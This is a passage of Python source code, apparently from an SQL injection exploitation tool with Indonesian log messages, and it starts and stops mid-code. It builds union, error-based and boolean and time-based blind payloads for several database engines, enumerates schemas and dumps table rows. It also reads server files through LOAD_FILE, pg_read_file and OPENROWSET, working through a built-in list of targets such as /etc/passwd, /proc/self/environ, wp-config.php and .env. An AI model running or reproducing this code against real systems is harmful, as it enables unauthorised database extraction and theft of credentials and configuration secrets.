        if "T" in techs and (allowed is None or "blind-time" in allowed):
            order.append(("blind-time", self._via_blind_time))
        if not order:
            return None
        for name, fn in order:
            try:
                v = fn(query)
            except Exception as e:
                dbg("fetch [%s] gagal (%s): %s" % (name, note, e))
                v = None
            if v is not None:
                if use_cache and v != "":
                    self._fetch_cache[cache_key] = v
                if note:
                    dbg("fetch [%s] %s => %r" % (name, note, short_text(v, 120)))
                return v
        return None

    def _via_union(self, query):
        u = self.finding.techniques.get("U") or {}
        n = u.get("cols") or u.get("ncols")
        vis = u.get("vis")
        if not n or not vis:
            return None
        prefix = u.get("prefix", "")
        suffix = u.get("suffix", "")
        mark1 = "S77x" + rnd_str(4)
        mark2 = rnd_str(4) + "x77S"
        parts = ["NULL"] * int(n)
        pos = int(vis) - 1
        if pos < 0 or pos >= len(parts):
            pos = 0
        if self.dbms in ("PostgreSQL", "Oracle", "SQLite"):
            inner = "'%s'||CAST((%s) AS TEXT)||'%s'" % (mark1, query, mark2)
        elif self.dbms == "Microsoft SQL Server":
            inner = "'%s'+(CAST((%s) AS NVARCHAR(MAX)))+'%s'" % (mark1, query, mark2)
        else:
            inner = "CONCAT(0x%s,(%s),0x%s)" % (to_hex(mark1), query, to_hex(mark2))
        parts[pos] = inner
        tmpl = (PAYLOADS.get("union") or {}).get("union_null", "[P] UNION ALL SELECT [COLS][S]")
        pl = apply_tamper(render(tmpl, prefix, suffix, cols=",".join(parts)))
        r = self.req.send(self.point, self.point.value + pl)
        log_inject(self.point, pl, r, "enum-union", "query: " + short_text(query, 70))
        if not r.ok or is_blocked(r):
            return None
        m = re.search(re.escape(mark1) + r"(.*?)" + re.escape(mark2), r.text, re.S)
        return m.group(1) if m else None

    def _error_vector(self, sub):
        rnd = rnd_int()
        if self.dbms in ("MySQL", "MariaDB"):
            core = " AND extractvalue(1,concat(0x7e,(%s),0x7e))" % sub
            grep = r"XPATH syntax error: '~([^~]*)~'"
        elif self.dbms == "PostgreSQL":
            core = " AND %d=cast(('~'||(%s)||'~') as numeric)" % (rnd, sub)
            grep = r'invalid input syntax for (?:type )?numeric: "~([^"]*)~"'
        elif self.dbms == "Microsoft SQL Server":
            core = " AND %d=convert(int,('~'+(%s)+'~'))" % (rnd, sub)
            grep = r"value '~([^']*)~'"
        elif self.dbms == "Oracle":
            core = " AND %d=utl_inaddr.get_host_name('~'||(%s)||'~')" % (rnd, sub)
            grep = r"~([^~\n]{0,60})~"
        else:
            core = " AND %d=('~'||(%s)||'~')" % (rnd, sub)
            grep = r"~([^~<]{0,80})~"
        return "[P]%s[S]" % core, grep

    def _via_error(self, query, max_len=None):
        e = self.finding.techniques.get("E") or {}
        prefix = e.get("prefix", "")
        suffix = e.get("suffix", "")
        chunk = 20
        off = 1
        acc = ""
        guard = 0
        max_total = int(max_len or 65536)
        max_guard = min(200000, max(2000, (max_total // chunk) * 2 + 10))
        first_logged = False
        while guard < max_guard and len(acc) < max_total:
            guard += 1
            sub = self.dia["substr"].format(q=query, i=off, n=chunk)
            tmpl, grep = self._error_vector(sub)
            pl = apply_tamper(render(tmpl, prefix, suffix))
            r = self.req.send(self.point, self.point.value + pl)
            if not first_logged:
                log_inject(self.point, pl, r, "enum-error", "query: " + short_text(query, 70))
                first_logged = True
            if not r.ok:
                break
            m = re.search(grep, r.text, re.S)
            if not m:
                break
            piece = m.group(1)
            if piece == "":
                break
            if any(tok in piece for tok in ("MID(", "SUBSTR(", "SUBSTRING(", "concat(", "CONCAT(")):
                break
            acc += piece
            if len(piece) < chunk:
                break
            off += chunk
            if guard % 20 == 0 and CONF.get("show_inject"):
                progress_msg("error-based %s: %d karakter terbaca..." % (short_text(query, 30), len(acc)))
        return acc or None

    def _blind_true(self, cond):
        bt = self.finding.techniques.get("B") or {}
        if not bt:
            return False
        tmpl = "[P] AND %s[S]" % cond
        pl = apply_tamper(render(tmpl, bt.get("prefix", ""), bt.get("suffix", "")))
        r = self.req.send(self.point, self.point.value + pl)
        if self._btrue_ntext is None:
            rt = self.req.send(self.point, self.point.value + (bt.get("true") or ""))
            if rt.ok:
                self._btrue_ntext = rt.ntext
        if not r.ok or self._btrue_ntext is None:
            return False
        return ratio(self._btrue_ntext, r.ntext) >= 0.93

    def _blind_time(self, cond):
        tt = self.finding.techniques.get("T") or {}
        if not tt:
            return False
        T = max(1, int(CONF.get("sleep", 5) or 5))
        if self.dbms in ("MySQL", "MariaDB"):
            tmpl = "[P] AND IF((%s),SLEEP(%d),0)[S]" % (cond, T)
        elif self.dbms == "PostgreSQL":
            tmpl = "[P] AND (CASE WHEN (%s) THEN (SELECT 0 FROM PG_SLEEP(%d)) ELSE 0 END)=0[S]" % (cond, T)
        elif self.dbms == "Microsoft SQL Server":
            tmpl = "[P] IF(%s) WAITFOR DELAY '0:0:%d'[S]" % (cond, T)
        else:
            tmpl = "[P] AND (SELECT CASE WHEN (%s) THEN 1 ELSE 0 END)=1[S]" % cond
        pl = apply_tamper(render(tmpl, tt.get("prefix", ""), tt.get("suffix", "")))
        r = self.req.send(self.point, self.point.value + pl)
        return r.ok and r.elapsed >= T * 0.85

    def _blind(self, query, how, label="blind"):
        length_q = self.dia["length"].format(q=query)
        if not how("%s>0" % length_q):
            return ""
        lo, hi = 0, 1
        while hi < 4096 and how("%s>%d" % (length_q, hi)):
            lo = hi
            hi *= 2
        if hi >= 4096:
            hi = 4096
        while lo < hi:
            mid = (lo + hi) // 2
            if how("%s>%d" % (length_q, mid)):
                lo = mid + 1
            else:
                hi = mid
        length = lo
        chars = []
        for i in range(1, length + 1):
            ascii_q = self.dia["ascii"].format(q=query, i=i)
            a, b = 32, 126
            if how("%s>126" % ascii_q):
                a, b = 127, 255
            while a < b:
                mid = (a + b) // 2
                if how("%s>%d" % (ascii_q, mid)):
                    a = mid + 1
                else:
                    b = mid
            chars.append(chr(a))
            blind_progress(label, i, length, "".join(chars))
        if sys.stdout.isatty() and CONF.get("show_inject") and length:
            sys.stdout.write("\n")
            sys.stdout.flush()
        return "".join(chars)

    def _via_blind_bool(self, query):
        return self._blind(query, self._blind_true, "blind-boolean")

    def _via_blind_time(self, query):
        return self._blind(query, self._blind_time, "blind-time")

    # ---- enumerasi dasar --------------------------------------------------
    def banner(self):
        q = self.enum_q.get("banner", "version()")
        v = self.fetch(q, "banner")
        if v is None and self.dbms in ("MySQL", "MariaDB"):
            v = self.fetch("SELECT @@version", "banner")
        return v

    def current_user(self):
        return self.fetch(self.enum_q.get("current_user", "current_user()"), "current_user")

    def current_db(self):
        return self.fetch(self.enum_q.get("current_db", "database()"), "current_db")

    def hostname(self):
        return self.fetch(self.enum_q.get("hostname", "@@hostname"), "hostname")

    def _mysql_names_by_rows(self, expr, from_sql, where="", order_col=None, note=""):
        where_sql = (" WHERE " + where) if where else ""
        cnt_v = self.fetch("SELECT COUNT(*) FROM %s%s" % (from_sql, where_sql), note + " count")
        try:
            total = int(re.search(r"\d+", str(cnt_v or "")).group(0))
        except Exception:
            return []
        out = []
        order_sql = (" ORDER BY " + order_col) if order_col else ""
        for i in range(min(total, 5000)):
            q = "SELECT %s FROM %s%s%s LIMIT 1 OFFSET %d" % (expr, from_sql, where_sql, order_sql, i)
            v = self.fetch(q, "%s #%d" % (note, i + 1))
            if v is not None and str(v) != "":
                out.append(str(v))
        return out

    def dbs(self):
        v = self.fetch(self.enum_q.get("dbs"), "daftar database")
        if v is None:
            cur = self.current_db()
            return [cur] if cur else []
        names = self._split_list(v)
        if self.dbms in ("MySQL", "MariaDB"):
            cnt_v = self.fetch("SELECT COUNT(*) FROM information_schema.schemata", "jumlah db")
            try:
                total = int(re.search(r"\d+", str(cnt_v or "")).group(0))
            except Exception:
                total = -1
            if total >= 0 and len(names) != total:
                names = self._mysql_names_by_rows("schema_name", "information_schema.schemata",
                                                  order_col="schema_name", note="db")
        seen, out = set(), []
        for n in names:
            if n not in seen:
                seen.add(n)
                out.append(n)
        return out

    def tables(self, db=None):
        db = db or self.current_db()
        if self.dbms in ("MySQL", "MariaDB"):
            where = "table_schema=%s" % self._hexlit(db)
            q = "SELECT group_concat(table_name ORDER BY table_name SEPARATOR 0x7c) FROM information_schema.tables WHERE %s" % where
        elif self.dbms == "PostgreSQL":
            q = "SELECT string_agg(table_name,'|') FROM information_schema.tables WHERE table_schema='public'"
        elif self.dbms == "Microsoft SQL Server":
            q = "SELECT STRING_AGG(name,'|') FROM %s..sysobjects WHERE xtype='U'" % (str(db).replace("]", "]]"))
        elif self.dbms == "Oracle":
            q = "SELECT listagg(table_name,'|') WITHIN GROUP (ORDER BY table_name) FROM all_tables"
        else:
            q = "SELECT group_concat(name,'|') FROM sqlite_master WHERE type='table'"
        v = self.fetch(q, "daftar tabel %s" % db)
        names = self._split_list(v)
        if self.dbms in ("MySQL", "MariaDB"):
            cnt_v = self.fetch("SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=%s" %
                               self._hexlit(db), "jumlah tabel %s" % db)
            try:
                total = int(re.search(r"\d+", str(cnt_v or "")).group(0))
            except Exception:
                total = -1
            if total >= 0 and len(names) != total:
                names = self._mysql_names_by_rows("table_name", "information_schema.tables",
                                                  "table_schema=%s" % self._hexlit(db),
                                                  "table_name", "tabel")
        return [n for n in names if n]

    def columns_info(self, table, db=None):
        db = db or self.current_db()
        if self.dbms in ("MySQL", "MariaDB"):
            q = ("SELECT group_concat(CONCAT(column_name,0x3a,data_type) ORDER BY ordinal_position SEPARATOR 0x7c) "
                 "FROM information_schema.columns WHERE table_schema=%s AND table_name=%s" %
                 (self._hexlit(db), self._hexlit(table)))
        elif self.dbms == "PostgreSQL":
            q = ("SELECT string_agg(column_name||':'||data_type,'|') FROM information_schema.columns "
                 "WHERE table_name=%s" % self._sql_str(table))
        elif self.dbms == "Microsoft SQL Server":
            q = ("SELECT STRING_AGG(COLUMN_NAME+':'+DATA_TYPE,'|') FROM INFORMATION_SCHEMA.COLUMNS "
                 "WHERE TABLE_NAME=%s" % self._sql_str(table))
        elif self.dbms == "Oracle":
            q = ("SELECT listagg(column_name||':'||data_type,'|') WITHIN GROUP (ORDER BY column_name) "
                 "FROM user_tab_columns WHERE table_name=UPPER(%s)" % self._sql_str(table))
        else:
            q = "SELECT group_concat(name||':'||type,'|') FROM pragma_table_info(%s)" % self._sql_str(table)
        v = self.fetch(q, "kolom %s.%s" % (db, table))
        tokens = self._split_list(v)
        if self.dbms in ("MySQL", "MariaDB"):
            cnt_v = self.fetch("SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=%s AND table_name=%s" %
                               (self._hexlit(db), self._hexlit(table)), "jumlah kolom %s.%s" % (db, table))
            try:
                total = int(re.search(r"\d+", str(cnt_v or "")).group(0))
            except Exception:
                total = -1
            if total >= 0 and len(tokens) != total:
                tokens = self._mysql_names_by_rows("CONCAT(column_name,0x3a,data_type)",
                                                   "information_schema.columns",
                                                   "table_schema=%s AND table_name=%s" % (self._hexlit(db), self._hexlit(table)),
                                                   "ordinal_position", "kolom")
        out = []
        for tok in tokens:
            if ":" in tok:
                nm, tp = tok.split(":", 1)
            else:
                nm, tp = tok, ""
            nm = nm.strip()
            if nm:
                out.append({"name": nm, "type": tp.strip().upper()})
        return out

    def columns(self, table, db=None):
        return self.columns_info(table, db)

    def row_count(self, db, table, where=None):
        q = "SELECT COUNT(*) FROM %s%s" % (self._qtable(db, table), (" WHERE " + where) if where else "")
        v = self.fetch(q, "jumlah baris %s.%s" % (db, table))
        try:
            return int(re.search(r"\d+", str(v or "")).group(0))
        except Exception:
            return 0

    # ---- dump data per baris (akurat, tidak terpotong group_concat) --------
    def _col_expr(self, col, ctype):
        qc = self._qcol(col)
        if self._is_blob_type(ctype):
            if self.dbms in ("MySQL", "MariaDB", "SQLite"):
                return "IFNULL(HEX(%s),'')" % qc, True, True
            if self.dbms == "PostgreSQL":
                return "COALESCE(encode(%s::bytea,'hex'),'')" % qc, True, True
            if self.dbms == "Microsoft SQL Server":
                return "COALESCE(CONVERT(VARCHAR(MAX),%s,2),'')" % qc, True, True
            return "COALESCE(RAWTOHEX(%s),'')" % qc, True, True
        if self.dbms in ("MySQL", "MariaDB"):
            ct = (ctype or "").upper()
            numeric = any(x in ct for x in ("INT", "DECIMAL", "NUMERIC", "FLOAT", "DOUBLE",
                                            "YEAR", "DATE", "TIME", "BIT", "ENUM", "SET"))
            if numeric:
                return "IFNULL(CAST(%s AS CHAR),'')" % qc, False, False
            # HEX membuat teks aman dari HTML-escape, delimiter, newline, dan kutip.
            return "IFNULL(HEX(%s),'')" % qc, False, True
        if self.dbms == "PostgreSQL":
            return "COALESCE(CAST(%s AS TEXT),'')" % qc, False, False
        if self.dbms == "Microsoft SQL Server":
            return "COALESCE(CAST(%s AS NVARCHAR(MAX)),'')" % qc, False, False
        if self.dbms == "Oracle":
            return "NVL(TO_CHAR(%s),'')" % qc, False, False
        return "COALESCE(CAST(%s AS TEXT),'')" % qc, False, False

    def _row_expr(self, exprs):
        sep = "\x1f"
        if self.dbms in ("MySQL", "MariaDB"):
            return "CONCAT_WS(0x1f,%s)" % ",".join(exprs)
        if self.dbms == "PostgreSQL":
            return "concat_ws(chr(31),%s)" % ",".join(exprs)
        if self.dbms in ("SQLite", "Oracle"):
            return "||char(31)||".join(exprs) if self.dbms == "SQLite" else "||CHR(31)||".join(exprs)
        return "CONCAT_WS(CHAR(31),%s)" % ",".join(exprs)

    def dump_table_rows(self, table, columns=None, db=None, where=None, start=0, stop=None, progress=True):
        db = db or self.current_db()
        cols_info = self.columns_info(table, db)
        if not cols_info:
            warn("Tidak bisa ambil daftar kolom %s.%s" % (db, table))
            return []
        if columns and columns != "*" and columns != ["*"]:
            if isinstance(columns, str):
                wanted = [x.strip() for x in columns.split(",") if x.strip()]
            else:
                wanted = list(columns)
            by_name = {c["name"]: c for c in cols_info}
            cols_info = [by_name.get(n, {"name": n, "type": ""}) for n in wanted]
        exprs = []
        binary_flags = []
        hex_flags = []
        for c in cols_info:
            e, isb, ishex = self._col_expr(c["name"], c.get("type"))
            exprs.append(e)
            binary_flags.append(isb)
            hex_flags.append(ishex)
        row_expr = self._row_expr(exprs)
        total = self.row_count(db, table, where=where)
        start = max(0, int(start or 0))
        end = total if stop is None else min(total, int(stop))
        max_rows = int(CONF.get("max_rows", 0) or 0)
        if max_rows > 0:
            end = min(end, start + max_rows)
        if start >= end:
            return []
        info("Dump %s.%s: %d baris (kolom: %s)" %
             (db, table, end - start, ", ".join(c["name"] for c in cols_info)))
        where_sql = (" WHERE " + where) if where else ""
        tref = self._qtable(db, table)
        rows = []
        step = 1 if (end - start) <= 200 else max(1, (end - start) // 100)
        for idx in range(start, end):
            if self.dbms in ("MySQL", "MariaDB", "PostgreSQL", "SQLite"):
                q = "SELECT %s FROM %s%s LIMIT 1 OFFSET %d" % (row_expr, tref, where_sql, idx)
            elif self.dbms == "Microsoft SQL Server":
                q = ("SELECT %s FROM %s%s ORDER BY (SELECT NULL) OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY" %
                     (row_expr, tref, where_sql, idx))
            else:
                q = ("SELECT %s FROM %s%s OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY" %
                     (row_expr, tref, where_sql, idx))
            v = self.fetch(q, "baris %d %s.%s" % (idx, db, table),
                           max_len=int(CONF.get("max_cell_len", 2 * 1024 * 1024) or (2 * 1024 * 1024)),
                           use_cache=False)
            if v is None:
                warn("Gagal baca baris %d pada %s.%s, lanjut baris berikutnya" % (idx, db, table))
                continue
            vals = str(v).split("\x1f", len(cols_info) - 1)
            while len(vals) < len(cols_info):
                vals.append("")
            row = []
            for ci, val in enumerate(vals[:len(cols_info)]):
                if binary_flags[ci]:
                    row.append("0x" + val if val else "")
                elif hex_flags[ci]:
                    if not val:
                        row.append("")
                    else:
                        try:
                            row.append(binascii.unhexlify(val).decode("utf-8", "replace"))
                        except Exception:
                            row.append(val)
                else:
                    row.append(val)
            rows.append(row)
            if progress and ((idx - start) % step == 0 or idx == end - 1):
                progress_msg("Dump %s.%s: baris %d/%d" % (db, table, idx - start + 1, end - start))
        return rows

    def dump_table(self, table, columns, db=None, where=None, start=0, stop=None):
        return self.dump_table_rows(table, columns, db=db, where=where, start=start, stop=stop)

    # ---- baca file dari server via SQLi (LOAD_FILE / HEX / BASE64 / BLOB) ---
    def _chunk_size_for_read(self):
        techs = getattr(self.finding, "techniques", {}) or {}
        if "U" in techs:
            return max(128, min(8192, int(CONF.get("blob_chunk", 2048) or 2048)))
        if "E" in techs:
            return 64
        if "B" in techs:
            return 16
        return 32

    def read_file_via_sqli(self, filepath):
        """Baca file biner dari server lewat SQLi, chunk per chunk agar utuh."""
        if not filepath:
            return None
        filepath = html_lib.unescape(str(filepath).strip())
        if not filepath:
            return None
        if self.dbms in ("MySQL", "MariaDB"):
            lit = self._hexlit(filepath)
            len_v = self.fetch("LENGTH(LOAD_FILE(%s))" % lit, "panjang file %s" % filepath)
            try:
                total = int(re.search(r"\d+", str(len_v or "")).group(0))
            except Exception:
                return None
            if total <= 0:
                return None
            chunk = self._chunk_size_for_read()
            data = bytearray()
            off = 1
            steps = 0
            while off <= total:
                n = min(chunk, total - off + 1)
                q = "HEX(SUBSTRING(LOAD_FILE(%s),%d,%d))" % (lit, off, n)
                h = self.fetch(q, "file %s offset %d/%d" % (os.path.basename(filepath), off, total))
                if h is None:
                    return None
                hs = str(h).strip()
                if hs.lower().startswith("0x"):
                    hs = hs[2:]
                if not hs:
                    return None
                try:
                    data.extend(binascii.unhexlify(hs))
                except Exception:
                    return None
                off += n
                steps += 1
                if steps % 5 == 0 or off > total:
                    progress_msg("LOAD_FILE %s: %d/%d byte (%.0f%%)" % (
                        os.path.basename(filepath), min(off - 1, total), total,
                        100.0 * min(off - 1, total) / total))
            return bytes(data)
        if self.dbms == "PostgreSQL":
            lit = self._sql_str(filepath)
            len_v = self.fetch("LENGTH(pg_read_file(%s))" % lit, "panjang file %s" % filepath)
            try:
                total = int(re.search(r"\d+", str(len_v or "")).group(0))
            except Exception:
                return None
            if total <= 0:
                return None
            chunk = self._chunk_size_for_read()
            data = bytearray()
            off = 1
            while off <= total:
                n = min(chunk, total - off + 1)
                q = "encode(SUBSTRING(pg_read_file(%s) FROM %d FOR %d),'hex')" % (lit, off, n)
                h = self.fetch(q, "pg_read_file %s offset %d/%d" % (os.path.basename(filepath), off, total))
                if h is None:
                    return None
                try:
                    data.extend(binascii.unhexlify(str(h).strip()))
                except Exception:
                    return None
                off += n
            return bytes(data)
        if self.dbms == "Microsoft SQL Server":
            # OPENROWSET(BULK ...) tidak selalu bisa dipanggil dalam subquery UNION;
            # coba satu query penuh dulu (jika gagal, kembalikan None).
            lit = self._sql_str(filepath)
            q = ("SELECT CONVERT(VARCHAR(MAX), CAST(BulkColumn AS VARBINARY(MAX)), 2) "
                 "FROM OPENROWSET(BULK %s, SINGLE_BLOB) AS x" % lit)
            h = self.fetch(q, "OPENROWSET %s" % filepath, max_len=8 * 1024 * 1024)
            if h is None:
                return None
            try:
                return binascii.unhexlify(str(h).strip())
            except Exception:
                return None
        return None

    def read_blob_column(self, table, column, where=None, db=None):
        db = db or self.current_db()
        tref = self._qtable(db, table)
        w = (" WHERE " + where) if where else ""
        q = "SELECT HEX(%s) FROM %s%s LIMIT 1" % (self._qcol(column), tref, w)
        h = self.fetch(q, "blob %s.%s.%s" % (db, table, column))
        if not h:
            return None
        hs = str(h).strip()
        if hs.lower().startswith("0x"):
            hs = hs[2:]
        try:
            return binascii.unhexlify(hs)
        except Exception:
            return None

    def save_read_file(self, filepath, data, out_dir):
        if not data:
            return None
        path = self._save_bytes(data, out_dir, os.path.basename(str(filepath)) or None, "file")
        if path:
            good("File disimpan: %s (%d bytes)" % (path, len(data)))
        return path

    def read_common_files(self):
        """Coba baca sekumpulan file umum dari server via SQLi LOAD_FILE."""
        common = [
            "/etc/passwd", "/etc/hosts", "/etc/hostname", "/etc/my.cnf", "/etc/mysql/my.cnf",
            "/proc/self/environ", "/proc/self/cmdline",
            "/var/www/html/config.php", "/var/www/html/configuration.php",
            "/var/www/html/wp-config.php", "/var/www/html/.env", "/var/www/html/.htaccess",
            "/var/www/html/index.php", "/var/www/html/admin/config.php",
            "/var/www/html/uploads/config.php", "/var/www/html/uploads/.htaccess",
            "/var/www/html/uploads/foto.jpg", "/var/www/html/uploads/foto.png",
            "/var/www/html/uploads/image.jpg", "/var/www/html/uploads/image.png",
            "/var/www/html/uploads/1.jpg", "/var/www/html/uploads/1.png",
            "/var/www/html/uploads/1.pdf", "/var/www/html/uploads/document.pdf",
            "/var/www/html/images/foto.jpg", "/var/www/html/images/image.png",
            "/var/www/html/img/foto.jpg", "/var/www/html/img/image.png",
            "/var/www/html/files/document.pdf", "/var/www/html/files/file.pdf",
            "/var/www/html/docs/document.pdf", "/var/www/html/document.pdf",
            "/var/www/html/upload/foto.jpg", "/var/www/html/upload/image.png",
            "/var/www/html/media/foto.jpg", "/var/www/html/media/image.png",
            "/var/www/html/pub/document.pdf", "/var/www/html/public/document.pdf",
        ]
        results = {}
        total = len(common)
        th = max(1, int(CONF.get("file_read_threads", 10) or 10))
        done = [0]

        def one(path):
            try:
                data = self.read_file_via_sqli(path)
            except Exception as e:
                dbg("baca file umum %s gagal: %s" % (path, e))
                data = None
            with PRINT_LOCK:
                done[0] += 1
                n = done[0]
            progress_msg("Baca file umum [%d/%d]: %s%s" % (
                n, total, path, " -> %d bytes" % len(data) if data else " (tidak terbaca)"))
            if data:
                good("File via SQLi terbaca: %s (%d bytes)" % (path, len(data)))
                return path, data
            return path, None

        if th > 1 and total > 1:
            with ThreadPoolExecutor(max_workers=min(th, total)) as ex:
                for path, data in ex.map(one, common):
                    if data:
                        results[path] = data
        else:
            for path in common:
                _, data = one(path)
                if data:
                    results[path] = data
        return results

    # ---- helper penyimpanan file asli --------------------------------------
    def _unique_path(self, out_dir, name):
        os.makedirs(out_dir, exist_ok=True)
        path = os.path.join(out_dir, name)
        base, ext = os.path.splitext(name)
        i = 1
        while os.path.exists(path):
            path = os.path.join(out_dir, "%s_%d%s" % (base, i, ext))
            i += 1
        return path

    def _safe_filename(self, name, default="file"):
        s = html_lib.unescape(str(name or "")).strip().strip('"\'')
        s = unquote(s.split("?")[0].split("#")[0]).replace("\\", "/")
        s = os.path.basename(s)
        s = re.sub(r'[\x00-\x1f<>:"|?*]+', "_", s).strip(" .")
        return (s[:180] or default)

    def _save_bytes(self, data, out_dir, filename_hint=None, default_prefix="file"):
        if not data:
            return None
        ext_guess = guess_ext_from_bytes(data[:64])
        if ext_guess == ".bin":
            try:
                data.decode("utf-8")
                if not looks_binary_bytes(data[:512]):
                    ext_guess = ".txt"
            except Exception:
                pass
        hint = self._safe_filename(filename_hint) if filename_hint else ""
        if not hint:
            hint = "%s_%s%s" % (default_prefix, rnd_str(6), ext_guess if ext_guess != ".bin" else ".bin")
        else:
            hbase, hext = os.path.splitext(hint)
            hext_l = hext.lower()
            if not hext:
                hint = hint + (ext_guess if ext_guess != ".bin" else ".bin")
            elif ext_guess != ".bin":
                alias = {
                    ".jpg": (".jpg", ".jpeg"), ".jpeg": (".jpg", ".jpeg"),
                    ".tif": (".tif", ".tiff"), ".tiff": (".tif", ".tiff"),
                    ".htm": (".htm", ".html"), ".html": (".htm", ".html"),
                }
                office = (".docx", ".xlsx", ".pptx", ".odt", ".ods", ".odp", ".epub", ".jar")
                allowed = alias.get(ext_guess, (ext_guess,))
                mismatch = (hext_l not in allowed)
                if mismatch:
                    if ext_guess == ".zip" and hext_l in office:
                        mismatch = False
                    elif hext_l == ".bin" or ext_guess in (".jpg", ".jpeg", ".png", ".gif", ".webp", ".bmp",
                                                           ".svg", ".ico", ".pdf", ".doc", ".docx", ".xls",
                                                           ".xlsx", ".ppt", ".pptx", ".zip", ".rar", ".7z",
                                                           ".gz", ".tar", ".mp4", ".mp3", ".avi", ".mov",
                                                           ".wmv", ".txt", ".csv", ".xml", ".json"):
                        mismatch = True
                if mismatch:
                    hint = hbase + ext_guess
        path = self._unique_path(out_dir, hint)
        with open(path, "wb") as fh:
            fh.write(data)
        return path

    def _filename_from_response(self, url, headers):
        cd = (headers or {}).get("Content-Disposition", "")
        m = re.search(r"filename\*?=(?:UTF-8'')?\"?([^\";]+)\"?", cd or "", re.I)
        if m:
            n = self._safe_filename(m.group(1))
            if n:
                return n
        base = self._safe_filename(os.path.basename(unquote(urlsplit(url).path)), "")
        if base and "." in base:
            return base
        ctype = (headers or {}).get("Content-Type", "").split(";")[0].strip().lower()
        ext = mimetypes.guess_extension(ctype) if ctype else None
        return "file_%s%s" % (rnd_str(6), ext or ".bin")

    def _discover_prefixes(self, url, html):
        if self._prefix_cache:
            return self._prefix_cache
        prefixes = []
        p = urlsplit(url)
        origin = "%s://%s" % (p.scheme, p.netloc)
        base_dir = (p.path.rsplit("/", 1)[0] + "/") if "/" in p.path else "/"
        if base_dir not in prefixes:
            prefixes.append(base_dir)
        for m in re.finditer(r'(?:src|href|data-src|poster)\s*=\s*["\']([^"\']+)["\']', html or "", re.I):
            raw = html_lib.unescape(m.group(1)).strip()
            if not raw or raw.startswith(("data:", "javascript:", "#")):
                continue
            u = urljoin(url, raw)
            path = urlsplit(u).path
            if guess_ext_from_name(path) in (".jpg", ".jpeg", ".png", ".gif", ".webp", ".svg",
                                             ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".zip", ".mp4"):
                d = path.rsplit("/", 1)[0] + "/"
                if d not in prefixes:
                    prefixes.append(d)
        for d in COMMON_UPLOAD_DIRS:
            if d not in prefixes:
                prefixes.append(d)
        self._prefix_cache = prefixes[:40]
        return self._prefix_cache

    def _looks_like_file_value(self, val):
        if not val:
            return False
        s = str(val).strip().strip('"\'')
        if not s or len(s) > 400 or "\n" in s or "\r" in s:
            return False
        if s.lower().startswith(("data:image/", "data:application/pdf")):
            return True
        if s.lower().startswith(("http://", "https://")):
            return True
        ext_re = (r"\.(jpe?g|png|gif|bmp|webp|svg|ico|pdf|docx?|xlsx?|pptx?|zip|rar|7z|gz|tar|"
                  r"mp4|mp3|avi|mov|wmv|txt|csv|xml|json)$")
        clean = s.split("?")[0].split("#")[0]
        if not re.search(ext_re, clean, re.I):
            return False
        if " " in s and "/" not in s and "\\" not in s:
            return False
        return True

    def _try_decode_text_blob(self, val):
        s = str(val or "").strip()
        if not s:
            return None
        if s.lower().startswith("data:"):
            if ";base64," in s:
                try:
                    raw = base64.b64decode(s.split(";base64,", 1)[1], validate=False)
                    if raw:
                        return raw
                except Exception:
                    pass
            return None
        if len(s) < 40:
            return None
        if len(s) % 4 == 0 and re.fullmatch(r"[A-Za-z0-9+/=\s]+", s):
            try:
                raw = base64.b64decode("".join(s.split()), validate=False)
                if len(raw) > 16 and (guess_ext_from_bytes(raw[:64]) != ".bin" or looks_binary_bytes(raw[:512])):
                    return raw
            except Exception:
                pass
        h = s[2:] if s.lower().startswith("0x") else s
        if len(h) >= 32 and len(h) % 2 == 0 and re.fullmatch(r"[0-9a-fA-F]+", h):
            try:
                raw = binascii.unhexlify(h)
                if guess_ext_from_bytes(raw[:64]) != ".bin":
                    return raw
            except Exception:
                pass
        return None

    def _download_url_file(self, u, out_dir, referer=""):
        try:
            r = self.http_sess.get(u, timeout=CONF.get("timeout", 20), verify=False,
                                   stream=True, headers={"Accept": "*/*", "Referer": referer or ""})
            if r.status_code != 200:
                return None
            ctype = (r.headers.get("Content-Type") or "").lower()
            data = r.content
            if not data:
                return None
            head = data[:300].lstrip().lower()
            ext = guess_ext_from_name(urlsplit(u).path)
            binary_ext = (".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".ico", ".pdf",
                          ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".zip", ".rar",
                          ".7z", ".gz", ".tar", ".mp4", ".mp3", ".avi", ".mov", ".wmv")
            if head.startswith((b"<!doctype html", b"<html")) and ext not in (".html", ".htm", ".txt", ".xml", ".svg"):
                return None
            if "text/html" in ctype and ext not in (".html", ".htm", ".txt", ".xml", ".svg"):
                return None
            if ext in binary_ext and ("json" in ctype or "text/plain" in ctype):
                got = guess_ext_from_bytes(data[:64])
                if got == ".bin" or (got in (".txt", ".html", ".htm", ".json", ".xml")):
                    return None
            if ext in binary_ext:
                got = guess_ext_from_bytes(data[:64])
                if got in (".html", ".htm", ".txt", ".json") and ext not in (".txt", ".png", ".jpg", ".jpeg"):
                    return None
            name = self._filename_from_response(u, r.headers)
            path = self._save_bytes(data, out_dir, name, "file")
            if not path:
                return None
            entry = {
                "file": os.path.basename(path),
                "path": path,
                "size": len(data),
                "mime": ctype.split(";")[0].strip() or (mimetypes.guess_type(path)[0] or "application/octet-stream"),
                "source": "http",
                "url": u,
            }
            good("File diunduh via HTTP: %s (%d bytes) <- %s" % (path, len(data), u))
            return entry
        except Exception as e:
            dbg("Unduh gagal %s: %s" % (u, e))
            return None

    def download_asset(self, value, out_dir, page_url=None, row_idx=None, col=None):
        """Unduh file asli dari nilai kolom (URL, path relatif/absolut, Base64, LOAD_FILE)."""
        val = html_lib.unescape(str(value or "")).strip().strip('"\' ')
        if not val or val.lower() in ("null", "none", "-", "0", "undefined"):
            return None
        if val in self._asset_cache:
            return self._asset_cache[val]
        self._asset_cache[val] = None
        page_url = page_url or self.page_url or current_target()
        if page_url and not self.page_html:
            try:
                r = self.req.send(self.point, self.point.value)
                if r.ok:
                    self.page_html = r.text
            except Exception:
                pass
        # data URI / base64 / hex dalam teks
        raw = self._try_decode_text_blob(val)
        if raw:
            hint = "decoded_%s_row%s" % (col or "file", row_idx if row_idx is not None else 0)
            path = self._save_bytes(raw, out_dir, hint, "decoded")
            if path:
                entry = {"file": os.path.basename(path), "path": path, "size": len(raw),
